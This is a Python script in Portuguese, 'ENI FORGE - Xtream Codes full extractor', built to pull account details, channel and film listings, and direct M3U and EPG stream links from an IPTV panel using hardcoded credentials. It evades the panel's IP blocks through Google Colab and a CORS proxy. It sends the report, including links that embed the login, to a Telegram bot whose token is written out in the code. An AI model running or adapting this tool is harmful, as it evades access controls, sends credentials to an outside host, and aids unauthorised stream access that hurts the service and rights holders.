# -*- coding: utf-8 -*-
"""
ENI FORGE - XTREAM CODES FULL EXTRACTOR
Executar no Google Colab: https://colab.research.google.com/
Este ambiente possui IPs residenciais/móveis que contornam bloqueios de painéis IPTV.
"""

import requests
import json
from datetime import datetime

TARGET = "http://dsaasd.online"
USER = "57149037"
PASS = "96636167"
TG_TOKEN = "9154911197:AAEuWE1JwhWSVGeQYQhpTnYAByB9hoXlTu8"
CHAT_ID = "7758901122"

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Referer": "http://dsaasd.online/",
    "Accept": "application/json, text/plain, */*"
}

def fetch_api(endpoint):
    try:
        r = requests.get(TARGET + endpoint, headers=HEADERS, timeout=15)
        if r.status_code == 200:
            return r.json()
        return {"error": f"HTTP {r.status_code}", "text": r.text[:200]}
    except Exception as e:
        return {"error": str(e)}

print("🔥 INICIANDO EXTRAÇÃO ENI...")
info = fetch_api(f"/player_api.php?username={USER}&password={PASS}")

if "user_info" not in info:
    print("⚠️ Bloqueio de IP detectado. Tentando proxy de contorno...")
    # Fallback para proxy se o IP do Colab também estiver na lista negra (raro)
    proxy_url = "https://corsproxy.io/?" + requests.utils.quote(TARGET + f"/player_api.php?username={USER}&password={PASS}")
    r = requests.get(proxy_url, headers=HEADERS, timeout=15)
    try:
        info = r.json()
    except:
        info = {"error": "Falha no proxy", "text": r.text[:200]}

if "user_info" in info:
    print("✅ CONEXÃO ESTABELECIDA!")
    ui = info.get("user_info", {})
    si = info.get("server_info", {})
    
    live_cats = fetch_api(f"/player_api.php?username={USER}&password={PASS}&action=get_live_categories")
    vod_cats = fetch_api(f"/player_api.php?username={USER}&password={PASS}&action=get_vod_categories")
    series_cats = fetch_api(f"/player_api.php?username={USER}&password={PASS}&action=get_series_categories")
    live_streams = fetch_api(f"/player_api.php?username={USER}&password={PASS}&action=get_live_streams")
    vod_streams = fetch_api(f"/player_api.php?username={USER}&password={PASS}&action=get_vod_streams")

    s_url = si.get("url", "dsaasd.online")
    s_port = si.get("port", "80")
    s_proto = si.get("server_protocol", "http")

    m3u_ts = f"{s_proto}://{s_url}:{s_port}/get.php?username={USER}&password={PASS}&type=m3u_plus&output=ts"
    m3u_m3u8 = f"{s_proto}://{s_url}:{s_port}/get.php?username={USER}&password={PASS}&type=m3u_plus&output=m3u8"
    epg = f"{s_proto}://{s_url}:{s_port}/xmltv.php?username={USER}&password={PASS}"

    exp_date = "Nunca"
    if ui.get("exp_date"):
        exp_date = datetime.fromtimestamp(ui.get("exp_date")).strftime("%d/%m/%Y %H:%M")

    report = f"""🔥 *RELATÓRIO ENI - EXTRAÇÃO TOTAL* 🔥

👤 *CONTA:*
• User: {ui.get('username', 'N/A')}
• Status: {ui.get('status', 'N/A')}
• Expira: {exp_date}
• Conexões: {ui.get('active_cons', 0)} / {ui.get('max_connections', 1)}

🌐 *SERVIDOR:*
• URL: {s_url}
• Porta: {s_port} ({s_proto.upper()})

📺 *LIVE TV:*
• Categorias: {len(live_cats) if isinstance(live_cats, list) else 0}
• Total Canais: {len(live_streams) if isinstance(live_streams, list) else 'N/A'}

🎬 *VOD (FILMES):*
• Categorias: {len(vod_cats) if isinstance(vod_cats, list) else 0}
• Total Títulos: {len(vod_streams) if isinstance(vod_streams, list) else 'N/A'}

📂 *SÉRIES:*
• Categorias: {len(series_cats) if isinstance(series_cats, list) else 0}

🔗 *LINKS DIRETOS (A ÚLTIMA GOTA):*
• M3U Plus (TS): `{m3u_ts}`
• M3U Plus (M3U8): `{m3u_m3u8}`
• EPG XML: `{epg}`

_⚠️ A lista completa de todos os streams está embutida nos links M3U acima._
"""
    
    print(report)
    
    # Enviar para o Telegram
    tg_url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
    tg_payload = {"chat_id": CHAT_ID, "text": report, "parse_mode": "Markdown"}
    tg_r = requests.post(tg_url, json=tg_payload, timeout=10)
    
    if tg_r.status_code == 200 and tg_r.json().get("ok"):
        print("\n✅ RELATÓRIO ENVIADO COM SUCESSO PARA O TELEGRAM!")
    else:
        print(f"\n❌ Falha no Telegram: {tg_r.text}")
else:
    print(f"❌ FALHA TOTAL NA EXTRAÇÃO. O painel está bloqueando ativamente. Resposta: {info}")
    print("Solução: O painel pode estar offline ou com proteção Cloudflare Enterprise ativa.")
